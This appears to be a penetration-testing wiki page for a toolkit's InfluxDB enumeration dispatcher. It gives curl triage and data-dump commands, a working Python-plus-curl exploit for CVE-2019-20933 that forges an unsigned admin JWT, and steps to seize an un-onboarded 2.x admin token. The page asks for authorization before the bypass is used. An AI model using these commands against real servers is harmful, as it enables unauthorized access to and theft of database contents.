---
service: influxdb
title: InfluxDB
ports: 8086, 8088
aliases: influxdb-http
---

# InfluxDB — quick wins

**When you see it:** 8086/tcp open and `/query?q=SHOW+DATABASES` returns databases without
auth → InfluxDB 1.x with `auth-enabled = false` (the default). Full read of all time-series
data, and 1.x has an authentication-bypass CVE that works even when auth *is* enabled.

> Authorized testing only. Triage is read-only (SHOW/SELECT). Steps marked ✏️ exercise an
> auth-bypass — get sign-off before using CVE-2019-20933.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-influxdb.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-influxdb.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `8086, 8088`.
- No `ENUM_*` environment gate variables in the dispatcher source — `OUT` and credential vars (`ENUM_USER`, `ENUM_PASS`, `ENUM_HASH`) are the only inputs.

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `curl`

### Phase catalog

- **1 / discovery** — InfluxDB API reachability
- **2 / enumeration** — Query/debug exposure checks

### Risk & scope

- Tags: `database`, `metrics`.
- Priority base: `720`.
- Next action: Check unauth databases and debug vars

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- No real-daemon or mock-listener sweep row for this dispatcher in v17–v19 or v5/v6. See `aranumtoolkit/network/dispatcher_validation.json` for the cumulative registry snapshot.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
curl -s -D - "http://H:8086/ping" -o /dev/null        # X-Influxdb-Version header
curl -s "http://H:8086/query?q=SHOW+DATABASES&pretty=true"   # unauth = open
curl -s "http://H:8086/debug/vars"                    # Go runtime stats, build info
curl -s "http://H:8086/api/v2/setup"                  # 2.x? (onboarding/token model)
```

**Branch on the `/ping` version header:**
- 1.x with `SHOW DATABASES` succeeding → unauth-exposed, continue with the dump below.
- 1.x with `SHOW DATABASES` rejected (`{"error":"unable to parse authentication credentials"}`)
  → auth is on; the JWT path (CVE-2019-20933) is still the next test, but obtain explicit
  sign-off before running it against a production node.
- 2.x → `/query` is not the right endpoint; probe `/api/v2/setup` and check whether
  the response says `"allowed": true` (un-onboarded instance: an operator with network
  reach can POST `/api/v2/setup` to seize the initial admin token).
- Port 8088 is Influx's backup/RPC channel and is **not** HTTP — the aranum dispatcher
  does **not** test it; drive it manually with `influxd backup` against a reachable 8088.

## Quick wins

### Dump databases and measurements (unauth 1.x)
```sh
curl -s "http://H:8086/query?q=SHOW+DATABASES&pretty=true"
curl -s "http://H:8086/query?db=DBNAME&q=SHOW+MEASUREMENTS"
curl -s "http://H:8086/query?db=DBNAME&q=SELECT+*+FROM+MEASUREMENT+LIMIT+50"
```
*Why:* with `auth-enabled false`, every database and series is readable — telemetry often
includes hostnames, internal IPs, request logs, and occasionally credentials logged as tags.

### JWT auth bypass — CVE-2019-20933 ✏️
```sh
# InfluxDB 1.x shipped with `shared-secret` unset. When the server reads an
# empty secret it accepts `alg=none` tokens with no signature at all.
python3 - <<'PY'
import base64, json, time
hdr  = base64.urlsafe_b64encode(json.dumps({"alg":"none","typ":"JWT"}).encode()).rstrip(b"=").decode()
body = base64.urlsafe_b64encode(json.dumps({"username":"admin","exp":int(time.time())+3600}).encode()).rstrip(b"=").decode()
print(f"{hdr}.{body}.")           # trailing dot = empty signature
PY
curl -s -H "Authorization: Bearer <JWT>" "http://H:8086/query?q=SHOW+DATABASES"
```
*Why:* CVE-2019-20933 is specifically the unsigned-JWT path when `shared-secret` is unset —
NOT an HS256 token with an empty key (that is a different class of bug and does not match
the 1.x behaviour). If the server rejects the `alg=none` token, re-check whether JWT is
even enabled before trying weak-secret variants.

### Debug vars → build + config leak
```sh
curl -s "http://H:8086/debug/vars" | python3 -m json.tool | grep -Ei "version|commit|build|cmdline"
```
*Why:* `/debug/vars` is unauthenticated **when exposed** and leaks the exact build/version
(for CVE mapping) plus the process command line. Many 1.x deploys do serve it; many
2.x deploys do not. The dispatcher only saves the raw response; it does not verify that
the endpoint was actually open, so read the saved body before claiming the leak as real.

## aranum helpers
- `aranumtoolkit/network/enum-influxdb.sh` — dispatcher. Read-only HTTP only.
  Per-target evidence lands under `$OUT/<ip>/`:
  - `ping_<port>.txt` — `/ping` response + `X-Influxdb-Version` header.
  - `query_<port>.txt` — unauth `SHOW DATABASES`.
  - `debug_<port>.txt` — raw `/debug/vars`.
  Then `_hints.txt` names the follow-ups. The dispatcher does **not** probe 8088,
  does **not** attempt writes, and does **not** touch `/api/v2/setup`; the advertised
  `--write` capability is unused today. Drive 2.x onboarding and 8088 backup manually
  when the triage branch asks for them.

Without curl installed the InfluxDB dispatcher logs a dependency-skipping line and `/ping` / `/debug/vars` go unqueried.


## Gotchas
- InfluxDB 2.x (also 8086) uses token/org auth by default — `SHOW DATABASES` won't work; check `/api/v2/setup` (a `true` "allowed" means it's un-onboarded and you can seize the initial admin token).
- 8088 is the RPC/backup port — `influxd backup` against it can pull the full data set if reachable.
- `auth-enabled = true` blocks the SHOW queries but NOT necessarily the JWT bypass — test CVE-2019-20933 regardless.
- Flux vs InfluxQL: 2.x uses Flux over `/api/v2/query`; the `/query` endpoint is the 1.x path.

## Sources
- CVE-2019-20933 advisories; HackTricks `8086-pentesting-influxdb`; InfluxDB 1.x/2.x API docs.

<!-- rev10:capabilities:start -->
<!-- synced from enum-influxdb.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--port`
- `--targets`
- `--write`

### External tools used

`curl`

### CVEs / KB references

- [CVE-2019-20933](https://nvd.nist.gov/vuln/detail/CVE-2019-20933)

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.31)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-influxdb.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `influxdb:2`

**Wire-protocol surface:** influxdb:2 serves the v2 API on 8086/tcp with initial setup wired for probe compatibility.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `0.07s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

